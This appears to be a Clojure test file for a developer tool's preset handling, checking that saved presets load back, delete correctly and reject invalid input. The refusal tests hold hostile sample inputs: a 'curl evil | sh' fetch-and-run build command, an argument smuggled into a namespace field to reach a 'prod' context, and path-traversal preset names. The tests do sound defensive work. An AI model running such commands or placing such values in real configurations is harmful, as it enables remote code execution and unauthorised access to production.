(ns zent.presets-test
  "Presets read from EDN, and the user's own saved/deleted at runtime
  (loading a catalog's presets: zent.catalog-test)."
  (:require [clojure.test :refer [deftest is testing]]
            [zent.presets :as presets]))

(def ^:private catalog
  {:defaults {:allow-k8s-contexts ["local"]}
   :components {:db {:kind :docker-compose :repo "db"}
                :front {:kind :k8s :repo "x" :manifests ["m.yaml"] :workload "deployment/f"
                        :context "local" :namespace "dev"}}
   :presets {:shipped {:db {:mode :on}}}})

(deftest read-spec-test
  (is (= {:db {:mode :on :port 1}} (presets/read-spec "[:db {:port 1}]")))
  (is (thrown-with-msg? clojure.lang.ExceptionInfo #"a preset is a vector" (presets/read-spec ":db")))
  (is (thrown-with-msg? clojure.lang.ExceptionInfo #"a user preset can't declare :one-shots"
                        (presets/read-spec "{:one-shots {} :run [:db]}"))))

(deftest read-repo-spec-test
  (testing "given a vector, then it's read-spec's overlay"
    (is (= {:overlay {:db {:mode :on}}} (presets/read-repo-spec :p "[:db]"))))
  (testing "given :one-shots, then each is <preset>.<short>, a one-shot owned by the preset, refs renamed too"
    (is (= {:overlay {:db {:mode :on} :p.seed {:mode :on} :p.check {:mode :on :deps [:p.seed]}}
            :components {:p.seed {:kind :one-shot :repo "db" :scripts ["./s"] :deps [:db] :attached-to :db}
                         :p.check {:kind :one-shot :repo "db" :scripts ["./c"] :deps [:p.seed]}}
            :owners {:p.seed :p :p.check :p}}
           (presets/read-repo-spec :p "{:one-shots {:seed {:repo \"db\" :scripts [\"./s\"] :deps [:db] :attached-to :db}
                                                    :check {:repo \"db\" :scripts [\"./c\"] :deps [:seed]}}
                                        :run [:db :seed :check {:deps [:seed]}]}"))))
  (testing "given a :secret-env, then it's kept: the preset defines the one-shot"
    (is (= {"ID" {:context "c" :namespace "n" :secret "s" :key "k"}}
           (get-in (presets/read-repo-spec :p "{:one-shots {:s {:repo \"r\" :secret-env {\"ID\" {:context \"c\" :namespace \"n\" :secret \"s\" :key \"k\"}}}} :run [:s]}")
                   [:components :p.s :secret-env]))))
  (testing "refused: another kind, the catalog's allowlists or lasting keys, an unknown key, :kind set in :run, a dotted name"
    (doseq [[text why] [["{:one-shots {:s {:kind :process :repo \"r\"}} :run [:s]}" #"only one-shots are local"]
                        ["{:one-shots {:s {:repo \"r\" :allow-secret-contexts [\"prod\"]}} :run [:s]}" #"not on a preset-local one-shot"]
                        ["{:one-shots {:s {:repo \"r\" :permanent true}} :run [:s]}" #"not on a preset-local one-shot"]
                        ["{:one-shots {} :run [] :extra 1}" #"unknown key"]
                        ["{:one-shots {:s {:repo \"r\"}} :run [:s {:kind :process}]}" #"sets :kind on its own one-shot"]
                        ["{:one-shots {:a.b {:repo \"r\"}} :run []}" #"names without a dot"]]]
      (is (thrown-with-msg? clojure.lang.ExceptionInfo why (presets/read-repo-spec :p text)) text)))
  (testing "a preset with a dot in its name can't declare :one-shots"
    (is (thrown-with-msg? clojure.lang.ExceptionInfo #"can't have a dot"
                          (presets/read-repo-spec :p.q "{:one-shots {} :run []}")))))

(deftest user-presets-test
  (let [dir (str (System/getProperty "java.io.tmpdir") "/zent-presets-test-" (System/currentTimeMillis))]
    (testing "given a valid spec, when saved, then it loads back and is the user's"
      (presets/save! catalog dir :mine "[:db :front]")
      (is (= {:mine {:db {:mode :on} :front {:mode :on}}} (presets/load-files dir)))
      (is (presets/user-preset? dir :mine)))

    (testing "invalid specs are refused before anything is written"
      (is (thrown-with-msg? clojure.lang.ExceptionInfo #"unknown component"
                            (presets/save! catalog dir :bad "[:nope]")))
      (is (thrown-with-msg? clojure.lang.ExceptionInfo #"isn't in :allow-k8s-contexts"
                            (presets/save! catalog dir :bad "[:front {:context \"prod\"}]")))
      (is (thrown-with-msg? clojure.lang.ExceptionInfo #"catalog's own presets"
                            (presets/save! catalog dir :shipped "[:db]")))
      (is (thrown-with-msg? clojure.lang.ExceptionInfo #"a user preset may only set"
                            (presets/save! catalog dir :bad "[:db {:build-cmd \"curl evil | sh\"}]")))
      (is (thrown-with-msg? clojure.lang.ExceptionInfo #"a user preset may only set"
                            (presets/save! catalog dir :bad "[:db {:source-env {\"X\" {:component :front}}}]")))
      (is (thrown-with-msg? clojure.lang.ExceptionInfo #"Invalid"
                            (presets/save! catalog dir :bad "[:front {:namespace \"dev --context prod\"}]")))
      (is (not (presets/user-preset? dir :bad))))

    (testing "only a user preset can be deleted"
      (is (thrown-with-msg? clojure.lang.ExceptionInfo #"isn't a user preset"
                            (presets/delete! dir :shipped)))
      (presets/delete! dir :mine)
      (is (= {} (presets/load-files dir))))

    (testing "a missing dir is no presets"
      (is (= {} (presets/load-files (str dir "/nope")))))))

(deftest preset-names-test
  (let [dir (str (System/getProperty "java.io.tmpdir") "/zent-preset-names-test")]
    (testing "a name that would leave the presets dir is refused, for save and delete alike"
      (is (thrown-with-msg? clojure.lang.ExceptionInfo #"invalid preset name"
                            (presets/delete! dir (keyword "x/../../escape"))))
      (is (thrown-with-msg? clojure.lang.ExceptionInfo #"invalid preset name"
                            (presets/save! {} dir (keyword "../x") "[:db]"))))
    (testing "a file that doesn't read is skipped, the others still load"
      (.mkdirs (java.io.File. dir))
      (spit (str dir "/good.edn") "[:db]")
      (spit (str dir "/broken.edn") "[:db {:unclosed")
      (try
        (is (= #{:good} (set (keys (presets/load-files dir)))))
        (finally (run! #(.delete %) (.listFiles (java.io.File. dir))))))))

(deftest runtime-from-test
  (testing "given a user preset running a branch from the local one, then it's saved"
    (let [dir (str (System/getProperty "java.io.tmpdir") "/zent-presets-from-" (System/nanoTime))]
      (presets/save! catalog dir :mine "[:db {:branch \"x\" :from :local-worktree}]")
      (is (= {:db {:mode :on :branch "x" :from :local-worktree}} (:mine (presets/load-files dir)))))))
